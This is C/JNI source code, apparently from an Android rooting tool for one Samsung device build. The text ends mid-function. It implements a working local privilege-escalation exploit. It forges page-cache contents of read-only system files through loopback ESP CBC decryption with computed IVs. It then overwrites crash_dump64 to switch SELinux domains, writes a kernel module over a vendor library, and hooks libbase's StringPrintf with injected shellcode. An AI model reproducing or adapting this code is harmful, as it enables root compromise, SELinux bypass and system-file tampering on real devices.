#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <sched.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <time.h>
#include <sys/utsname.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <jni.h>
#include "reporter.h"
#include "aes256.h"
#include "hmac_sha256.h"

static jmethodID report_mid;

JNIEXPORT jint JNI_OnLoad(JavaVM *vm, void *reserved __attribute__((unused))) {
    JNIEnv *env;
    (*vm)->GetEnv(vm, (void **)&env, JNI_VERSION_1_4);
    jclass clz = (*env)->FindClass(env, "df/root/IReporter");
    report_mid = (*env)->GetMethodID(env, clz, "report", "(Ljava/lang/String;)V");
    return JNI_VERSION_1_4;
}


struct PatchRestore {
    const char *lib;
    uint64_t shell_off;
    size_t   shell_padded;
    char    *shell_orig;   /* heap-allocated original shellcode bytes */
    uint64_t tramp_aligned;
    uint8_t  tramp_orig[16];
    uint64_t hook_off;
    uint32_t hook_insn;
    int      prepared;     /* shellcode written, original trampoline saved */
    int      tramp_valid;  /* arm attempted: original trampoline may be restored */
};

void reportfmt(struct Reporter *r, const char *fmt, ...) {
    if (!r) return;
    va_list va; va_start(va, fmt);
    char buf[1024]; vsnprintf(buf, sizeof(buf), fmt, va);
    jstring s = (*r->env)->NewStringUTF(r->env, buf);
    (*r->env)->CallVoidMethod(r->env, r->obj, report_mid, s);
    (*r->env)->ExceptionClear(r->env);
    (*r->env)->DeleteLocalRef(r->env, s);
}

static const char kCrashDump[] = "/apex/com.android.runtime/bin/crash_dump64";
static const char kHzH4KoTarget[] = "/vendor/lib64/libstagefright_flacdec.so";
static const off_t kHzH4KoTargetBytes = 106120;
static const char kHzH4Kernel[] = "5.4.242-32179049-abG990EXXSOHZH4";
static const char kHookLibrary[] = "/system/lib64/libbase.so";
static const char kHookSymbol[] = "_ZN7android4base12StringPrintfEPKcz";
static const uint64_t kExpectedHookOffset = 0x17e20;
static const uint64_t kExpectedShellOffset = 0x2bb60;
static const uint32_t kExpectedFirstInsn = 0xd104c3ff; /* sub sp, sp, #0x130 */
static char    *libbase_hzh4_ko_target;

/* SA parameters set by Java via nativeRunAll() before any patching. */
static int      g_encap_port;
static int      g_sender_port;
static uint32_t g_spi;
static uint8_t  g_aes_key[32];
static uint8_t  g_hmac_key[32];
static int      g_icv_len;    /* auth truncation in bytes (128-bit → 16) */
static uint32_t g_seq = 1;   /* monotonically increasing per-write */
int             g_fast_mode;  /* boot: skip serve window + cleanup */
volatile int    g_window_close; /* load flow bitti: pencereyi erken kapat */
volatile int    g_root_service_external; /* Java proved uid=0 through the exec'd FIFO service. */

/* IV = AES256_ECB_DEC(key, old_content) XOR desired
 * When kernel CBC-decrypts: plaintext = AES_DEC(key, ciphertext) XOR IV
 *   = AES_DEC(key, old_content) XOR IV
 *   = AES_DEC(key, old_content) XOR (AES_DEC(key, old_content) XOR desired)
 *   = desired
 */
static void compute_iv(const uint8_t old_content[16], const uint8_t desired[16], uint8_t iv[16]) {
    uint8_t dec[16];
    aes256_ecb_decrypt(g_aes_key, old_content, dec);
    for (int i = 0; i < 16; i++)
        iv[i] = dec[i] ^ desired[i];
}

/* Read 16 bytes from vendor file at offset using crash_dump bridge (read mode).
 * crash_dump64 has been overwritten with splicehelper which supports argv[3]="r".
 */
static int read_vendor_content(off_t offset, uint8_t buf[16], struct Reporter *reporter) {
    int rdpipe[2];
    if (pipe(rdpipe) < 0) { REPORTLN("pipe failed: %s", strerror(errno)); return -1; }

    char offstr[24];
    snprintf(offstr, sizeof(offstr), "%ld", (long)offset);

    int pid = (int)syscall(__NR_clone, SIGCHLD | CLONE_VFORK | CLONE_VM, 0, 0, 0, 0);
    if (pid < 0) {
        REPORTLN("vfork failed: %s", strerror(errno));
        close(rdpipe[0]); close(rdpipe[1]);
        return -1;
    }
    if (pid == 0) {
        close(rdpipe[0]);
        if (rdpipe[1] != 0) {
            if (dup2(rdpipe[1], 0) < 0) _exit(1);
            close(rdpipe[1]);
        }
        execl(kCrashDump, "crashdump64", offstr, libbase_hzh4_ko_target, "r", NULL);
        _exit(1);
    }
    close(rdpipe[1]);
    int status;
    TEMP_FAILURE_RETRY(waitpid(pid, &status, 0));
    int n = 0;
    if (WIFEXITED(status) && WEXITSTATUS(status) == 0)
        n = (int)TEMP_FAILURE_RETRY(read(rdpipe[0], buf, 16));
    close(rdpipe[0]);
    if (n != 16) {
        if (WIFEXITED(status))
            REPORTLN("read_vendor at 0x%lx got %d bytes (exit %d)",
                     (long)offset, n, WEXITSTATUS(status));
        else if (WIFSIGNALED(status))
            REPORTLN("read_vendor at 0x%lx got %d bytes (signal %d)",
                     (long)offset, n, WTERMSIG(status));
        else
            REPORTLN("read_vendor at 0x%lx got %d bytes (status 0x%x)",
                     (long)offset, n, status);
        return -1;
    }
    return 0;
}

/* Send one CBC write.
 * ESP layout: SPI(4) + Seq(4) + IV(16) + ciphertext==file_page(16) = 40 bytes.
 * use_helper=0: splice file_fd page directly (system file, untrusted_app can open)
 * use_helper=1: exec crash_dump64 (splicehelper splice mode) to put vendor page in pipe
 * sk_send: connected UDP socket, created once by patch_file_cbc and reused across writes.
 */
static int do_one_write_cbc(int sk_send, int file_fd, off_t offset,
                            const uint8_t iv[16], const uint8_t old_content[16],
                            int use_helper, struct Reporter *reporter) {
    int ret = -1;

    int pfd[2];
    if (pipe(pfd) < 0) { REPORTLN("pipe failed: %s", strerror(errno)); return -1; }
    fcntl(pfd[1], F_SETPIPE_SZ, 65536);

    /* ESP header: SPI(4) + seq(4) + IV(16) = 24 bytes */
    uint32_t seq = g_seq++;
    uint8_t hdr[24];
    *(uint32_t *)(hdr + 0) = htonl(g_spi);
    *(uint32_t *)(hdr + 4) = htonl(seq);
    memcpy(hdr + 8, iv, 16);

    /* HMAC-SHA256 over ESP_hdr(8) || IV(16) || ciphertext(16) = 40 bytes */
    uint8_t hmac_msg[40];
    memcpy(hmac_msg,      hdr,         8);   /* SPI + seq */
    memcpy(hmac_msg + 8,  iv,          16);  /* IV */
    memcpy(hmac_msg + 24, old_content, 16);  /* ciphertext = file page */
    uint8_t hmac_full[32];
    hmac_sha256(g_hmac_key, 32, hmac_msg, 40, hmac_full);

    /* vmsplice header + IV (24 bytes) */
    struct iovec iov1 = {.iov_base = hdr, .iov_len = 24};
    if (vmsplice(pfd[1], &iov1, 1, SPLICE_F_GIFT) != 24) {
        REPORTLN("vmsplice hdr failed: %s", strerror(errno)); goto out_pipe;
    }

    /* splice ciphertext from file (16 bytes, page-cache reference) */
    if (use_helper) {
        char offstr[24];
        snprintf(offstr, sizeof(offstr), "%ld", (long)offset);
        int pid = (int)syscall(__NR_clone, SIGCHLD | CLONE_VFORK | CLONE_VM, 0, 0, 0, 0);
        if (pid < 0) { REPORTLN("vfork failed: %s", strerror(errno)); goto out_pipe; }
        if (pid == 0) {
            if (pfd[1] != 1 && dup2(pfd[1], 1) < 0) _exit(1);
            execl(kCrashDump, "crashdump64", offstr, libbase_hzh4_ko_target, NULL);
            _exit(1);
        }
        int st;
        TEMP_FAILURE_RETRY(waitpid(pid, &st, 0));
        if (!(WIFEXITED(st) && WEXITSTATUS(st) == 0)) {
            REPORTLN("splice helper failed status=0x%x", st);
            goto out_pipe;
        }
    } else {
        off_t off = offset;
        if (splice(file_fd, &off, pfd[1], NULL, 16, SPLICE_F_MOVE) != 16) {
            REPORTLN("splice file failed: %s", strerror(errno)); goto out_pipe;
        }
    }

    /* vmsplice ICV (truncated HMAC) */
    struct iovec iov2 = {.iov_base = hmac_full, .iov_len = (size_t)g_icv_len};
    if (vmsplice(pfd[1], &iov2, 1, SPLICE_F_GIFT) != g_icv_len) {
        REPORTLN("vmsplice ICV failed: %s", strerror(errno)); goto out_pipe;
    }

    /* splice pipe → UDP: 24 + 16 + icv_len bytes */
    {
        int total = 24 + 16 + g_icv_len;
        ssize_t s = splice(pfd[0], NULL, sk_send, NULL, total, 0);
        ret = (s == total) ? 0 : -1;
        if (ret) REPORTLN("splice pipe->udp: %zd expected %d", s, total);
    }

out_pipe:
    close(pfd[0]); close(pfd[1]);
    return ret;
}

/* Patch len bytes of payload into file starting at file offset foff.
 * Writes in 16-byte CBC blocks.
 * For system files (use_helper=0): reads old_content with pread().
 * For vendor files (use_helper=1): reads old_content via crash_dump bridge.
 * len must be a multiple of 16.
 */
static int patch_file_cbc(const char *path, const char *payload, size_t len,
                           size_t foff, int use_helper, struct Reporter *reporter) {
    if (len % 16 != 0) {
        REPORTLN("patch_file_cbc: len=%zu not multiple of 16", len);
        return -1;
    }

    int sk_send = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk_send < 0) { REPORTLN("socket failed: %s", strerror(errno)); return -1; }
    {
        int opt = 1;
        setsockopt(sk_send, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
        struct sockaddr_in src = {
            .sin_family = AF_INET,
            .sin_port   = htons((uint16_t)g_sender_port),
            .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
        };
        if (bind(sk_send, (struct sockaddr *)&src, sizeof(src)) < 0)
            REPORTLN("bind port %d failed: %s", g_sender_port, strerror(errno));
        struct sockaddr_in dst = {
            .sin_family = AF_INET,
            .sin_port   = htons((uint16_t)g_encap_port),
            .sin_addr   = {.s_addr = htonl(INADDR_LOOPBACK)},
        };
        if (connect(sk_send, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
            REPORTLN("connect failed: %s", strerror(errno));
            close(sk_send); return -1;
        }
    }

    int file_fd = -1;
    if (!use_helper) {
        file_fd = open(path, O_RDONLY);
        if (file_fd < 0) {
            REPORTLN("open %s failed: %s", path, strerror(errno));
            close(sk_send); return -1;
        }
    }

    int rc = 0;
    for (size_t i = 0; i < len / 16; i++) {
        off_t off = (off_t)(foff + i * 16);
        uint8_t old_content[16] = {0};

        if (use_helper) {
            if (read_vendor_content(off, old_content, reporter) < 0) {
                rc = -1; break;
            }
        } else {
            if (pread(file_fd, old_content, 16, off) != 16) {
                REPORTLN("pread at 0x%lx failed: %s", (long)off, strerror(errno));
                rc = -1; break;
            }
        }

        uint8_t desired[16] = {0};
        memcpy(desired, payload + i * 16, 16);

        uint8_t iv[16];
        compute_iv(old_content, desired, iv);

        if (do_one_write_cbc(sk_send, file_fd, off, iv, old_content, use_helper, reporter) < 0) {
            REPORTLN("write #%zu at 0x%lx failed", i, (long)off);
            rc = -1; break;
        }
        if (i % 32 == 0) {
            REPORTLN("%zu ...", i * 16);
        }
    }

    if (!use_helper) close(file_fd);
    close(sk_send);
    if (rc == 0) REPORTLN("patched %zu bytes to %s+0x%zx", len, path, foff);
    return rc;
}

/* ---- KO and splicehelper blobs (identical layout to DFReroot) ---- */

extern char libbase_hzh4_start[];
extern char libbase_hzh4_data[];
extern uint32_t libbase_hzh4_len;
extern char libbase_hzh4_first_inst_copy[];
extern uint32_t libbase_hzh4_ko_target_off;

int find_hook_target(const char *lib, const char *sym,
                     uint64_t *hook, uint64_t *payload, uint32_t *first_insn,
                     size_t shellcode_size, struct Reporter *reporter);

asm(
    ".section .rodata\n"
    ".global dirtyfrag_ko_16_5_4_start\n.global dirtyfrag_ko_16_5_4_end\n"
    "dirtyfrag_ko_16_5_4_start:\n.incbin \"ko/dirtyfrag-android16-5.4.ko\"\ndirtyfrag_ko_16_5_4_end:\n"
);

asm(
    ".section .rodata\n"
    ".global splice_helper_start\n.global splice_helper_end\n"
    "splice_helper_start:\n.incbin \"splicehelper\"\nsplice_helper_end:\n"
);

extern char dirtyfrag_ko_16_5_4_start[], dirtyfrag_ko_16_5_4_end[];
extern char splice_helper_start[], splice_helper_end[];

struct KoImage { int android_release, kver_major, kver_minor; const char *start, *end; };

static const struct KoImage *select_ko_image(int andr, int major, int minor) {
    static const struct KoImage imgs[] = {
        {16, 5, 4, dirtyfrag_ko_16_5_4_start, dirtyfrag_ko_16_5_4_end},
    };
    for (size_t i = 0; i < sizeof(imgs)/sizeof(imgs[0]); i++) {
        if (imgs[i].kver_major == major && imgs[i].kver_minor == minor &&
            imgs[i].android_release == andr) return &imgs[i];
    }
    /* Never reuse a same-kernel image from another Android release. */
    return NULL;
}

static int read_device_versions(int *andr, int *major, int *minor) {
    struct utsname u;
    if (uname(&u) != 0) return -1;
    if (sscanf(u.release, "%d.%d", major, minor) != 2) return -1;
    const char *m = strstr(u.release, "android");
    if (m) {
        *andr = atoi(m + 7);
        return (*andr > 0) ? 0 : -1;
    }
    /* Samsung kernels (including HZH4) carry no "android" marker: use
     * ro.build.version.release through the stable NDK property API. */
    {
        char val[92] = { 0 };
        extern int __system_property_get(const char *, char *);
        if (__system_property_get("ro.build.version.release", val) > 0) {
            *andr = atoi(val);
            return (*andr > 0) ? 0 : -1;
        }
    }
    return -1;
}

/* Java checks are user-interface gates, not a security boundary. Repeat every
 * exact HZH4 property and the full kernel release in native code before any
 * page-cache write. Similar Exynos models and other 5.4 builds stay blocked. */
static int native_hzh4_preflight(struct Reporter *reporter) {
    extern int __system_property_get(const char *, char *);
    static const struct { const char *key, *expected; } properties[] = {
        {"ro.product.model", "SM-G990E"},
        {"ro.product.device", "r9s"},
        {"ro.build.version.incremental", "G990EXXSOHZH4"},
        {"ro.build.version.release", "16"},
        {"ro.build.version.sdk", "36"},
        {"ro.build.version.security_patch", "2026-08-05"},
    };
    REPORTLN("@phase native_hzh4_preflight");
    for (size_t i = 0; i < sizeof(properties) / sizeof(properties[0]); i++) {
        char value[128] = {0};
        if (__system_property_get(properties[i].key, value) <= 0 ||
            strcmp(value, properties[i].expected) != 0) {
            REPORTLN("HZH4 native preflight rejected %s='%s' (expected %s)",
                     properties[i].key, value, properties[i].expected);
            return -1;
        }
    }
    struct utsname kernel = {0};
    if (uname(&kernel) != 0 || strcmp(kernel.release, kHzH4Kernel) != 0) {
        REPORTLN("HZH4 native preflight rejected kernel '%s'",
                 kernel.release[0] ? kernel.release : "unreadable");
        return -1;
    }
    REPORTLN("* HZH4 native preflight confirmed; kernel=%s", kernel.release);
    return 0;
}

/* Pad payload to a multiple of 16 bytes in a heap buffer.
 * Caller must free() the returned pointer.
 */
static char *pad16(const char *data, size_t len, size_t *out_len) {
    size_t padded = (len + 15) & ~(size_t)15;
    char *buf = calloc(1, padded);
    if (buf) memcpy(buf, data, len);
    *out_len = padded;
    return buf;
}


/* o1s: pread-based verify for app-readable targets (apex/system libs).
 * Returns bad-block count. */
static size_t patch_verify_pread(const char *path, const char *payload,
                                 size_t len, size_t foff,
                                 struct Reporter *reporter) {
    int fd = open(path, O_RDONLY);
    size_t bad = 0;
    if (fd < 0)
        return (size_t)-1;
    for (size_t i = 0; i < len; i += 16) {
        uint8_t rb[16];
        if (pread(fd, rb, 16, (off_t)(foff + i)) != 16 ||
            memcmp(rb, payload + i, 16) != 0) {
            if (bad < 4)
                REPORTLN("verify: MISMATCH %s+0x%zx", path, foff + i);
            bad++;
        }
    }
    close(fd);
    return bad;
}

/* Snapshot a one-block guard band on each side of the patched region. A lost
 * packet is not the only stray-write risk: a 16-byte block can land just
 * outside the target range, and the target readback alone cannot see it. */
static int guard_band_snapshot(const char *path, size_t foff, size_t len,
                               uint8_t lo[16], uint8_t hi[16]) {
    int fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    int valid = 0;
    if (foff >= 16 && pread(fd, lo, 16, (off_t)(foff - 16)) == 16)
        valid |= 1;
    if (pread(fd, hi, 16, (off_t)(foff + len)) == 16)
        valid |= 2;
    close(fd);
    return valid;
}

/* o1s: write + verify + retry (loopback UDP can drop post-splice packets
 * before ESP decrypt; recompute IVs from current content each round). */
static int g_round0_bad = 0; /* cumulative pre-arm first-round divergences, including vendor */
static int patch_checked(const char *path, const char *payload, size_t len,
                         size_t foff, struct Reporter *reporter) {
    uint8_t lo0[16] = {0}, hi0[16] = {0};
    int guard_valid = guard_band_snapshot(path, foff, len, lo0, hi0);
    if (guard_valid < 0) {
        REPORTLN("verify %s: guard band snapshot failed", path);
        return -1;
    }
    for (int round = 0; round < 5; round++) {
        int rc = patch_file_cbc(path, payload, len, foff, 0, reporter);
        if (rc)
            return rc;
        size_t bad = patch_verify_pread(path, payload, len, foff, reporter);
        if (bad != (size_t)-1) {
            uint8_t lo1[16] = {0}, hi1[16] = {0};
            int guard_now = guard_band_snapshot(path, foff, len, lo1, hi1);
            if (guard_now < 0) {
                REPORTLN("verify %s: guard band re-read failed", path);
                bad++;
            } else if (((guard_valid & 1) && (guard_now & 1) && memcmp(lo0, lo1, 16)) ||
                       ((guard_valid & 2) && (guard_now & 2) && memcmp(hi0, hi1, 16))) {
                REPORTLN("verify: GUARD BAND changed at %s+0x%zx", path, foff);
                bad++;
            }
        }
        REPORTLN("verify %s: %zu/%zu bad (round %d)", path, bad, len / 16,
                 round);
        if (round == 0) {
            g_round0_bad += (int)bad;
            if (bad) {
                REPORTLN("round-0 divergence: %s bad=%zu cumulative=%d",
                         path, bad, g_round0_bad);
            }
        }
        if (!bad)
            return 0;
        usleep(200000);
    }
    return -1;
}

static int patch_ko(struct Reporter *reporter) {
    REPORTLN("@phase native_patch_crash_dump");
    if (strcmp(libbase_hzh4_ko_target, kHzH4KoTarget) != 0) {
        REPORTLN("unsupported HZH4 vendor target: %s", libbase_hzh4_ko_target);
        return 1;
    }
    /* pick KO image */
    int andr = 0, major = 0, minor = 0;
    if (read_device_versions(&andr, &major, &minor) != 0) {
        REPORTLN("Unable to match kernel version - possibly unsupported Non-GKI device"); return 1;
    }
    const struct KoImage *ko = select_ko_image(andr, major, minor);
    if (!ko) {
        REPORTLN("unsupported kernel %d.%d android %d", major, minor, andr); return 1;
    }
    REPORTLN("* ko android%d-%d.%d (%d bytes)",
             ko->android_release, ko->kver_major, ko->kver_minor,
             (int)(ko->end - ko->start));

    /* patch #1: write splicehelper into crash_dump64 page cache.
     * After this, exec'ing kCrashDump runs our splicehelper in crash_dump
     * SELinux domain (exec transition on the path label) and can open vendor files. */
    size_t sh_len_padded;
    char *sh_buf = pad16(splice_helper_start,
                         (size_t)(splice_helper_end - splice_helper_start),
                         &sh_len_padded);
    if (!sh_buf) return -1;
    REPORTLN("* patch #1 (crash_dump64 ← splicehelper, %zu bytes)", sh_len_padded);
    int ret = patch_checked(kCrashDump, sh_buf, sh_len_padded, 0, reporter);
    free(sh_buf);
    if (ret) { REPORTLN("patch #1 failed: %d", ret); return ret; }

    /* Java stat may be hidden by SELinux. Prove through the crash_dump
     * bridge that the exact HZH4 target is readable and reaches its
     * inventory-backed final block before modifying the vendor file. */
    REPORTLN("@phase native_df_self_probe");
    uint8_t target_probe[16];
    if (read_vendor_content(kHzH4KoTargetBytes - 16, target_probe, reporter) < 0) {
        REPORTLN("HZH4 vendor target is absent, unreadable, or smaller than %ldB",
                 (long)kHzH4KoTargetBytes);
        return -1;
    }
    REPORTLN("* HZH4 vendor target readable through crash_dump (>= %ldB)",
             (long)kHzH4KoTargetBytes);

    size_t ko_len_padded;
    char *ko_buf = pad16(ko->start, (size_t)(ko->end - ko->start), &ko_len_padded);
    if (!ko_buf) return -1;
    REPORTLN("@phase native_patch_vendor_df_self");

    /* patch #2: write KO into vendor lib via crash_dump bridge.
     * Loopback UDP can drop a packet after splice but before ESP decrypt
     * (service never drains its encap socket): rewrite + re-verify until
     * clean, recomputing IVs from current content each round. */
    int round;
    int verified = 0;
    /* Guard band just past the payload: the target readback cannot see a block
     * that landed outside the region. */
    uint8_t vendor_guard[16] = {0};
    int vendor_guard_valid = 0;
    if (ko_len_padded + 16 <= (size_t)kHzH4KoTargetBytes &&
        read_vendor_content((off_t)ko_len_padded, vendor_guard, reporter) == 0) {
        vendor_guard_valid = 1;
    }
    for (round = 0; round < 5; round++) {
    REPORTLN("* patch #2 round %d (%s <- dirtyfrag.ko, %zu bytes)", round, libbase_hzh4_ko_target, ko_len_padded);
    ret = patch_file_cbc(libbase_hzh4_ko_target, ko_buf, ko_len_padded, 0, 1, reporter);
    if (ret) REPORTLN("patch #2 failed: %d", ret);
    /* o1s verify: read back via bridge, memcmp against what we wrote */
    if (!ret) {
        size_t bad = 0;
        for (size_t i = 0; i < ko_len_padded; i += 16) {
            uint8_t rb[16];
            if (read_vendor_content((off_t)i, rb, reporter) < 0) {
                REPORTLN("verify: readback failed at 0x%zx", i);
                bad++;
                break;
            }
            if (memcmp(rb, ko_buf + i, 16) != 0) {
                if (bad < 4)
                    REPORTLN("verify: MISMATCH at 0x%zx", i);
                bad++;
            }
        }
        if (vendor_guard_valid) {
            uint8_t guard_now[16];
            if (read_vendor_content((off_t)ko_len_padded, guard_now, reporter) == 0 &&
                memcmp(guard_now, vendor_guard, 16) != 0) {
                REPORTLN("verify: vendor GUARD BAND changed at 0x%zx", ko_len_padded);
                bad++;
            }
        }
        REPORTLN("verify: %zu/%zu bad blocks", bad, ko_len_padded / 16);
        if (round == 0) {
            g_round0_bad += (int)bad;
            if (bad) {
                REPORTLN("round-0 divergence: vendor df_self bad=%zu cumulative=%d",
                         bad, g_round0_bad);
            }
        }
        if (!bad) {
            verified = 1;
            break;
        }
        usleep(200000);
    }
    }
    if (!ret && !verified) {
        REPORTLN("patch #2 verification failed after %d rounds; refusing to load a partial KO", round);
        ret = -1;
    }
    if (!ret) REPORTLN("@phase native_df_self_verified");
    free(ko_buf);
    return ret;
}

static int prepare_hook(const char *lib, const char *sym,
                        char *stage_data, uint32_t stage_len, char *stage_start,
                        char *first_inst_copy,
                        struct Reporter *reporter, struct PatchRestore *restore) {
    if (!restore) return -1;
    size_t padded = ((size_t)stage_len + 15) & ~(size_t)15;
    if (padded > 1168) {
        REPORTLN("***ABORT***: HZH4 stage exceeds the validated 1168-byte budget");
        return 1;
    }
    uint64_t hook_off, shell_off; uint32_t first_insn;
    if (find_hook_target(lib, sym, &hook_off, &shell_off, &first_insn,
                         padded, reporter)) {
        REPORTLN("find %s hook target failed", lib); return 1;
    }
    if (hook_off != kExpectedHookOffset || shell_off != kExpectedShellOffset ||
        first_insn != kExpectedFirstInsn) {
        REPORTLN("***ABORT***: HZH4 libbase layout differs from the reviewed image");
        return 1;
    }
    REPORTLN("%s hook=0x%lx shell=0x%lx len=%u", lib, hook_off, shell_off, stage_len);

    const uint32_t BRANCH = 0x14000000;
    uint32_t start_delta = (uint32_t)(stage_start - stage_data);
    uint32_t hook_insn = BRANCH | (((shell_off + start_delta - hook_off) >> 2) & 0x3ffffff);

    if (first_insn == hook_insn) {
        /* A fresh HZH4 attempt must never inherit an armed hook. Continuing
         * would bypass the controlled arm/trigger checkpoints below. */
        REPORTLN("***ABORT***: %s trampoline was already hooked", lib);
        return 1;
    }
    uint32_t jmpback = BRANCH |
        (((hook_off + 4) - (shell_off + stage_len - 4)) >> 2 & 0x3ffffff);
    *(uint32_t *)&stage_data[stage_len - 4] = jmpback;
    *(uint32_t *)&first_inst_copy[0] = first_insn;

    char *buf = pad16(stage_data, stage_len, &padded);
    if (!buf) return -1;

    restore->lib = lib;
    restore->shell_off = shell_off;
    restore->shell_padded = padded;
    restore->shell_orig = malloc(padded);
    if (!restore->shell_orig) {
        REPORTLN("***ABORT***: cannot allocate the libbase restoration backup");
        return -1;
    }
    int rfd = open(lib, O_RDONLY);
    if (rfd < 0 || pread(rfd, restore->shell_orig, padded, (off_t)shell_off) != (ssize_t)padded) {
        REPORTLN("***ABORT***: cannot preserve the original libbase staging bytes");
        if (rfd >= 0) close(rfd);
        free(restore->shell_orig);
        restore->shell_orig = NULL;
        return -1;
    }
    close(rfd);

    REPORTLN("* patching %s shellcode (trampoline disarmed)", lib);
    int ret = patch_checked(lib, buf, padded, shell_off, reporter);
    free(buf);
    if (ret) { REPORTLN("* patching %s shellcode failed", lib); return ret; }

    /* Save the trampoline but do not write it yet. HZH4 0.3.5 rebooted
     * during the old 500 ms live-hook settling window with zero bad blocks
     * and no early marker. Settle the shellcode writes before arming. */
    uint64_t aligned = hook_off & ~(uint64_t)15;
    int fd = open(lib, O_RDONLY);
    if (fd < 0 || pread(fd, restore->tramp_orig, 16, (off_t)aligned) != 16) {
        REPORTLN("pread %s trampoline block failed", lib);
        if (fd >= 0) close(fd);
        return -1;
    }
    close(fd);
    restore->tramp_aligned = aligned;
    restore->hook_off = hook_off;
    restore->hook_insn = hook_insn;
    restore->prepared = 1;
    REPORTLN("* %s shellcode prepared; trampoline remains disarmed", lib);
    return 0;
}

static int arm_hook(struct Reporter *reporter, struct PatchRestore *restore) {
    if (!restore || !restore->prepared || !restore->lib) {
        REPORTLN("hook arm refused: shellcode/trampoline were not prepared");
        return -1;
    }
    int pos = (int)(restore->hook_off & 15);
    uint8_t blk[16];
    memcpy(blk, restore->tramp_orig, 16);
    blk[pos+0] = (uint8_t)(restore->hook_insn      );
    blk[pos+1] = (uint8_t)(restore->hook_insn >>  8);
    blk[pos+2] = (uint8_t)(restore->hook_insn >> 16);
    blk[pos+3] = (uint8_t)(restore->hook_insn >> 24);

    /* From this point a partial write may already have armed the branch, so
     * cleanup must restore the saved trampoline even when verification fails. */
    restore->tramp_valid = 1;
    REPORTLN("* patching %s trampoline at 0x%lx", restore->lib, restore->hook_off);
    return patch_checked(restore->lib, (char *)blk, 16,
                         (size_t)restore->tramp_aligned, reporter);
}

/* This read-only check runs before patch_ko. In addition to proving that the
 * compact stage fits an executable code cave, pin the exact reviewed HZH4
 * StringPrintf offsets and PC-independent first instruction. A successful
 * readback alone cannot make an overlapping or different layout safe. */
static int preflight_hook_staging(struct Reporter *reporter) {
    uint64_t hook_off = 0, shell_off = 0;
    uint32_t first_insn = 0;
    size_t padded = ((size_t)libbase_hzh4_len + 15) & ~(size_t)15;
    REPORTLN("@phase native_hook_staging_preflight");
    if (padded > 1168 ||
        find_hook_target(kHookLibrary, kHookSymbol, &hook_off, &shell_off,
                         &first_insn, padded, reporter)) {
        REPORTLN("***ABORT***: no safe executable HZH4 staging; refusing the first file patch");
        return 1;
    }
    if (hook_off != kExpectedHookOffset || shell_off != kExpectedShellOffset ||
        first_insn != kExpectedFirstInsn) {
        REPORTLN("***ABORT***: expected hook=0x%lx shell=0x%lx first=0x%x, got 0x%lx/0x%lx/0x%x",
                 (unsigned long)kExpectedHookOffset, (unsigned long)kExpectedShellOffset,
                 kExpectedFirstInsn, (unsigned long)hook_off, (unsigned long)shell_off,
                 first_insn);
        return 1;
    }
    REPORTLN("* reviewed StringPrintf staging: hook=0x%lx shell=0x%lx padded=%zu first=0x%x",
             (unsigned long)hook_off, (unsigned long)shell_off, padded, first_insn);
    return 0;
}

static int restore_hook(struct PatchRestore *r, struct Reporter *reporter) {
    /* The mutex covers every post-clone state, including a worker blocked
     * before dfEX. dfEX covers a failed exec and dfm0 covers a ready script.
     * None may be restored under until the same native process receives
     * Java's fresh uid=0 proof through the external FIFO. Fail closed on
     * timeout, foreground loss, script failure and partial transitions. */
    if (access("/dev/df", F_OK) == 0 || access("/dev/dfEX", F_OK) == 0 ||
        access("/dev/dfm0", F_OK) == 0) {
        REPORTLN("@phase native_root_service_guard");
        __sync_synchronize();
        if (!g_root_service_external) {
            REPORTLN("worker/external transition has no FIFO uid=0 proof; keeping libbase untouched");
            return -1;
        }
        REPORTLN("@phase native_root_service_external");
    }
    if (r->tramp_valid) {
        REPORTLN("@phase native_restore_trampoline");
        REPORTLN("* restore trampoline in %s", r->lib);
        if (patch_checked(r->lib, (char *)r->tramp_orig, 16,
                          (size_t)r->tramp_aligned, reporter) != 0) {
            REPORTLN("trampoline restoration failed; keeping the stage untouched");
            return -1;
        }
        REPORTLN("@phase native_restore_trampoline_verified");
        /* The Java controller has stopped its property writers. Once the
         * original trampoline is verified, no new caller enters the stage.
         * Let an already-entered StringPrintf return before replacing its
         * bytes. This delay is disarmed, unlike the old live-hook settle. */
        usleep(250000);
        REPORTLN("@phase native_restore_quiesced");
    }
    /* Shellcode also needs restoration when preparation or the disarmed
     * settling phase fails before the trampoline was ever armed. */
    if (r->shell_orig) {
        REPORTLN("@phase native_restore_shellcode");
        REPORTLN("* restore shellcode in %s", r->lib);
        if (patch_checked(r->lib, r->shell_orig, r->shell_padded,
                          (size_t)r->shell_off, reporter) != 0) {
            REPORTLN("shellcode restoration failed readback");
            return -1;
        }
        REPORTLN("@phase native_restore_shellcode_verified");
    }
    return 0;
}

static void fadvise_drop(const char *path, struct Reporter *reporter) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) { REPORTLN("fadvise_drop open %s failed: %s", path, strerror(errno)); return; }
    posix_fadvise(fd, 0, 0, POSIX_FADV_DONTNEED);
    close(fd);
    REPORTLN("* cache dropped: %s", path);
}

static int createOrphanProcess(struct Reporter *reporter) {
    int pid = fork();
    if (pid < 0) { REPORTLN("fork failed: %s", strerror(errno)); return -1; }
    if (pid == 0) {
        int pid2 = fork();
        if (pid2 == 0) { sleep(1); _exit(0); }
        _exit(0);
    }
    TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
    return 0;
}

static int has_marker(const char *p) { return access(p, F_OK) == 0; }

static void report_insmod_error(struct Reporter *reporter, time_t trigger_time) {
    const char *path = "/data/local/tmp/inserr";
    struct stat st;
    if (stat(path, &st) != 0 || st.st_mtime < trigger_time) {
        REPORTLN("vendor insmod stderr: no fresh inserr from this attempt");
        return;
    }
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) {
        REPORTLN("vendor insmod stderr: inserr exists but is unreadable (%s)", strerror(errno));
        return;
    }
    char buf[769];
    ssize_t n = read(fd, buf, sizeof(buf) - 1);
    close(fd);
    if (n <= 0) {
        REPORTLN("vendor insmod stderr: fresh inserr is empty or unreadable");
        return;
    }
